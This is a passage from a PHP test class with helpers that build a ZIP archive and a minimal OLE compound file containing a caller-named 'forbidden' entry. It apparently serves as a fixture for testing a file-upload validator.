        $this->tempPaths[] = $path;
        $zip = new ZipArchive;
        $this->assertTrue($zip->open($path, ZipArchive::CREATE | ZipArchive::OVERWRITE));
        foreach ($entries as $name => $content) {
            $zip->addFromString($name, $content);
        }
        $zip->close();

        return $path;
    }

    private function makeMinimalOle(string $primaryStreamName, string $forbiddenEntryName, int $forbiddenType): string
    {
        $sectorSize = 512;
        $header = "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1".str_repeat("\x00", 504);
        $header = substr_replace($header, pack('v', 9), 30, 2); // 512-byte sectors
        $header = substr_replace($header, pack('v', 6), 32, 2); // 64-byte mini sectors
        $header = substr_replace($header, pack('V', 1), 44, 4); // 1 FAT sector
        $header = substr_replace($header, pack('V', 1), 48, 4); // first directory sector = 1
        $header = substr_replace($header, pack('V', 0xFFFFFFFE), 60, 4); // no miniFAT
        $header = substr_replace($header, pack('V', 0), 64, 4);
        $header = substr_replace($header, pack('V', 0xFFFFFFFE), 68, 4); // no DIFAT
        $header = substr_replace($header, pack('V', 0), 72, 4);
        $header = substr_replace($header, pack('V', 0), 76, 4); // DIFAT[0] = sector 0
        for ($i = 1; $i < 109; $i++) {
            $header = substr_replace($header, pack('V', 0xFFFFFFFF), 76 + $i * 4, 4);
        }

        // Sector 0: FAT
        $fat = str_repeat(pack('V', 0xFFFFFFFF), 128);
        $fat = substr_replace($fat, pack('V', 0xFFFFFFFD), 0, 4); // sector 0 = FAT
        $fat = substr_replace($fat, pack('V', 0xFFFFFFFE), 4, 4); // sector 1 = DIR EOC
        $fat = substr_replace($fat, pack('V', 0xFFFFFFFE), 8, 4); // sector 2 = Workbook stream EOC

        // Sector 1: Directory (4 entries x 128 bytes)
        $dir = $this->oleDirEntry('Root Entry', 5, 0xFFFFFFFE, 0)
            .$this->oleDirEntry($primaryStreamName, 2, 2, 512)
            .$this->oleDirEntry($forbiddenEntryName, $forbiddenType, 0xFFFFFFFE, 0)
            .str_repeat("\x00", 128);

        // Sector 2: Dummy stream content
        $stream = str_repeat('A', $sectorSize);

        $path = tempnam(sys_get_temp_dir(), 'adasi-qw-ole-');
        $this->tempPaths[] = $path;
        file_put_contents($path, $header.$fat.$dir.$stream);

        return $path;
    }

    private function oleDirEntry(string $name, int $type, int $startSector, int $size): string
    {
        $utf16 = mb_convert_encoding($name."\x00", 'UTF-16LE', 'UTF-8');
        $entry = str_pad($utf16, 64, "\x00");
        $entry .= pack('v', strlen($utf16));
        $entry .= chr($type);
        $entry .= "\x01"; // color
        $entry .= pack('VVV', 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF);
        $entry .= str_repeat("\x00", 36);
        $entry .= pack('VVV', $startSector, $size, 0);

        return str_pad($entry, 128, "\x00");
    }
}
